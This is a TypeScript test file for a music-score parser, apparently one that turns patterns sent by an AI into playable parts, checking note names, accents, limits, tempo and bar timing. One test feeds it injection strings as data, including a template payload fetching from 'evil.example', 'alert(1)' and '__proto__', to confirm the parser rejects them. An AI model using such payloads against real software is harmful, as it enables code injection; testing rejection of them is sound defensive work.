import { describe, expect, test } from 'bun:test';
import {
  ACCENT,
  GHOST,
  noteToMidi,
  parseScore,
  SCORE_LIMITS,
} from '../../src/js/core/stage-link/score.ts';
import {
  nextBar,
  secondsPerBar,
} from '../../src/js/frontend/stage-link/music-player.ts';

const one = (instrument: string, pattern: string, extra = {}) =>
  parseScore({ tempo: 90, parts: [{ instrument, pattern, ...extra }] });

function events(instrument: string, pattern: string) {
  const result = one(instrument, pattern);
  if (!result.ok) throw new Error(result.error);
  return result.score.parts[0]?.events;
}

function problem(input: unknown): string {
  const result = parseScore(input);
  if (result.ok) throw new Error('expected a refusal');
  return result.error;
}

describe('music an AI sends', () => {
  test('shares a bar evenly among its steps and holds across the bar line', () => {
    expect(events('pad', 'c3,eb3 - | _ g3 _ _ | _ -')).toEqual([
      { start: 0, length: 2, notes: [48, 51], weight: 1 },
      { start: 5, length: 5, notes: [55], weight: 1 },
    ]);
  });

  test('reads what is louder and what is softer', () => {
    expect(events('snare', 'X-xo')?.map(({ weight }) => weight)).toEqual([
      ACCENT,
      1,
      GHOST,
    ]);
    expect(events('keys', 'c3,e3! c3')).toMatchObject([
      { notes: [48, 52], weight: ACCENT },
      { notes: [48], weight: 1 },
    ]);
    expect(one('keys', 'c3 !').ok).toBe(false);
  });

  test('reads drum hits with or without spaces', () => {
    const spaced = events('kick', 'x - x -');
    expect(spaced).toEqual(events('kick', 'x-x-'));
    expect(spaced?.map((event) => event.start)).toEqual([0, 2]);
  });

  test('names notes the usual way', () => {
    expect(noteToMidi('a4')).toBe(69);
    expect(noteToMidi('Eb4')).toBe(63);
    expect(noteToMidi('f#2')).toBe(42);
    expect(noteToMidi('h4')).toBeNull();
  });

  test('says which step is wrong', () => {
    expect(
      problem({
        tempo: 90,
        parts: [
          { instrument: 'kick', pattern: 'x' },
          { instrument: 'keys', pattern: 'c3 | c3 h3' },
        ],
      }),
    ).toContain('Part 2 (keys), bar 2, step 2: "h3" is not a note');
  });

  test('takes nothing that looks like code', () => {
    for (const pattern of [
      's("bd*4")',
      // biome-ignore lint/suspicious/noTemplateCurlyInString: the attack
      '${fetch("//evil.example")}',
      'globalThis.x=1',
      'c3;alert(1)',
      '<c3 e3>',
      '__proto__',
    ]) {
      expect(one('keys', pattern).ok).toBe(false);
      expect(one('kick', pattern).ok).toBe(false);
    }
    expect(one('constructor', 'x').ok).toBe(false);
  });

  test('refuses more than a phone should be asked to play', () => {
    const { parts, stepsPerBar, bars, patternLength } = SCORE_LIMITS;
    const keys = (pattern: string) => ({
      tempo: 90,
      parts: [{ instrument: 'keys', pattern }],
    });
    expect(problem(keys('c3 '.repeat(stepsPerBar + 1)))).toContain('steps');
    expect(problem(keys('c3|'.repeat(bars + 1)))).toContain('bars');
    expect(problem(keys('c'.repeat(patternLength + 1)))).toContain('long');
    expect(problem(keys('c3,c3,c3,c3,c3,c3,c3'))).toContain('chord');
    expect(
      problem({
        tempo: 90,
        parts: Array(parts + 1).fill({ instrument: 'keys', pattern: 'c3' }),
      }),
    ).toContain('parts');
    expect(
      problem({
        tempo: 90,
        parts: Array(4).fill({
          instrument: 'hat',
          pattern: 'x'.repeat(stepsPerBar),
        }),
      }),
    ).toContain('busiest bar');
    for (const tempo of [0, 9000, Number.NaN, '90', null]) {
      expect(
        parseScore({ tempo, parts: [{ instrument: 'kick', pattern: 'x' }] }).ok,
      ).toBe(false);
    }
  });

  test('pulls levels into range and refuses ones that are not numbers', () => {
    const loud = one('keys', 'c3', { volume: 50, brightness: -4 });
    expect(loud.ok && loud.score.parts[0]).toMatchObject({
      volume: 1,
      brightness: 0,
    });
    expect(one('keys', 'c3', { volume: 'loud' }).ok).toBe(false);
  });

  test('counts the bar where uneven loops meet, not only the first pass', () => {
    // Full last bars of three-bar and four-bar loops first land together in
    // bar 12, long after both have played through once.
    const full = 'x'.repeat(SCORE_LIMITS.stepsPerBar);
    const threes = { instrument: 'hat', pattern: `-|-|${full}` };
    const fours = { instrument: 'clap', pattern: `-|-|-|${full}` };
    const apart = { tempo: 90, parts: [threes, threes] };
    expect(parseScore(apart).ok).toBe(true);
    expect(
      problem({ tempo: 90, parts: [threes, threes, fours, fours] }),
    ).toContain(`${4 * SCORE_LIMITS.stepsPerBar} notes start in the busiest`);
  });

  test('refuses a score that would be silent', () => {
    expect(
      problem({ tempo: 90, parts: [{ instrument: 'pad', pattern: '- -' }] }),
    ).toContain('nothing would sound');
  });
});

describe('keeping time', () => {
  test('new music waits for the next bar line of the old', () => {
    expect(secondsPerBar(120)).toBe(2);
    expect(nextBar(10, 120, 13.1)).toBe(14);
    expect(nextBar(10, 120, 14)).toBe(14);
    expect(nextBar(10, 120, 9)).toBe(10);
  });
});
